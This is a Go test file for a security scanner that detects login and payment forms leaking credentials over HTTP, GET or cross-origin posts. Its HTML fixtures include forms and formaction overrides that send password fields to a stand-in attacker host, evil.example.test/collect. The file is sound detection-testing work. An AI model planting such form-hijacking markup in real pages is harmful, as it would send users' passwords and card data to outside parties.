package formtransport

import (
	"strings"
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// Hardening 2026-12-16 (wave 3): adversarial FP/TP shapes.
// Every behaviour change below was confirmed failing first.

func TestHardeningCommentsAndQuotedLookalikes(t *testing.T) {
	entries := Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<!-- <form method="get" action="http://evil.example.test/"><input type="password"></form> -->`+
				`<form title="method=get action=http://evil.example.test/ >" method="post" action="/login">`+
				`<input type="password"></form>`),
		page("https://app.example.test/other",
			`<p>x</p><!-- <form method="get"><input type="password"></form>`),
	})
	if len(entries) != 1 || entries[0].Verdict != VerdictHTTPSPost ||
		entries[0].Hits != 1 {
		t.Fatalf("entries = %+v", entries)
	}
}

func TestHardeningEntitiesBackslashesAndPorts(t *testing.T) {
	entries := Analyze([]models.Exchange{
		page("https://app.example.test/login",
			// Entity-decoded method/action.
			`<form method="po&#115;t" action="http&#58;//app.example.test/login"><input type="password"></form>`+
				// Backslash action is a real cross-origin URL.
				`<form method="post" action="https:\\pay.example.test\charge"><input type="password"></form>`+
				`<form method="post" action="\\pay.example.test\charge"><input type="password"></form>`+
				// Default port with leading zeros is same-origin.
				`<form method="post" action="https://app.example.test:0443/login"><input type="password"></form>`),
	})
	by := verdicts(entries)
	if e := by[VerdictSensitiveOverHTTP]; !e.Loud || e.Hits != 1 {
		t.Fatalf("entries = %+v", entries)
	}
	// The http form is also cross-origin (scheme differs),
	// as in the existing sensitive-over-http shape.
	if e := by[VerdictCrossOriginSensitive]; !e.Loud || e.Hits != 3 {
		t.Fatalf("entries = %+v", entries)
	}
	if e := by[VerdictHTTPSPost]; e.Hits != 1 {
		t.Fatalf("entries = %+v", entries)
	}
}

func TestHardeningSubmitOverridesAndFormOwnership(t *testing.T) {
	entries := Analyze([]models.Exchange{
		// Submit-control formaction/formmethod override the
		// form's safe shape when that button is used.
		page("https://app.example.test/login",
			`<form method="post" action="/login"><input type="password">`+
				`<button formaction="http://evil.example.test/collect" formmethod="post">go</button>`+
				`<input type="submit" formmethod="get" value="go">`+
				// Inert controls do not override anything.
				`<button type="button" formaction="http://evil.example.test/x">no</button>`+
				`<button disabled formaction="http://evil.example.test/y">no</button>`+
				`</form>`),
		// Unclosed form extends to EOF: still a GET form.
		page("https://app.example.test/pay",
			`<form action="/pay"><input name="card_number" autocomplete="cc-number">`),
		// NBSP-padded method is invalid and defaults to GET.
		page("https://app.example.test/verify",
			"<form method=\"\u00a0post\u00a0\" action=\"/verify\"><input type=\"password\"></form>"),
	})
	by := verdicts(entries)
	if e := by[VerdictSensitiveOverHTTP]; !e.Loud || e.Hits != 1 {
		t.Fatalf("formaction override missed: %+v", entries)
	}
	viaGET := 0
	for _, e := range entries {
		if e.Verdict == VerdictSensitiveViaGET && e.Loud {
			viaGET += e.Hits
		}
	}
	if viaGET != 3 {
		t.Fatalf("entries = %+v", entries)
	}
	if e := by[VerdictHTTPSPost]; e.Hits != 1 {
		t.Fatalf("base form shape lost: %+v", entries)
	}
}

func TestHardeningFieldClassShapesAndHuge(t *testing.T) {
	huge := strings.Repeat("x", 100000)
	entries := Analyze([]models.Exchange{
		page("https://app.example.test/a",
			// Prefixed autocomplete tokens still declare the
			// sensitive field class.
			`<form method="get" action="/a"><input name="field1" autocomplete="billing cc-number"></form>`+
				`<form method="get" action="/b"><input name="field2" autocomplete="section-x one-time-code"></form>`+
				// Glued-letter name lookalikes are plain fields,
				// and a disabled password field is not submitted.
				`<form method="get" action="/c"><input name="cardinal_direction"><input name="hotpot"></form>`+
				`<form method="get" action="/d"><input type="password" disabled></form>`),
		page("https://app.example.test/e",
			`<form method="post" action="/e"><input type="password" name="`+huge+`"></form>`),
	})
	by := verdicts(entries)
	if e := by[VerdictSensitiveViaGET]; !e.Loud || e.Hits != 2 {
		t.Fatalf("entries = %+v", entries)
	}
	if e := by[VerdictHTTPSPost]; e.Hits != 1 {
		t.Fatalf("entries = %+v", entries)
	}
	if len(entries) != 2 {
		t.Fatalf("entries = %+v", entries)
	}
	for _, e := range entries {
		if strings.Contains(e.Detail(), huge[:64]) {
			t.Fatalf("detail leaks huge name")
		}
	}
	// Direct helper boundaries.
	if autocompleteToken("section-x shipping") != "" ||
		autocompleteToken("home tel") != "tel" ||
		effectivePort(mustParse(t, "https://h.example.test:0")) != "0" ||
		templateOf("://bad") != "/" {
		t.Fatalf("helper boundary mismatch")
	}
	attrs := parseAttrs(`<input disabled name='a' name="b">`)
	if _, ok := attrs["disabled"]; !ok || attrs["name"] != "a" {
		t.Fatalf("parseAttrs = %v", attrs)
	}
}
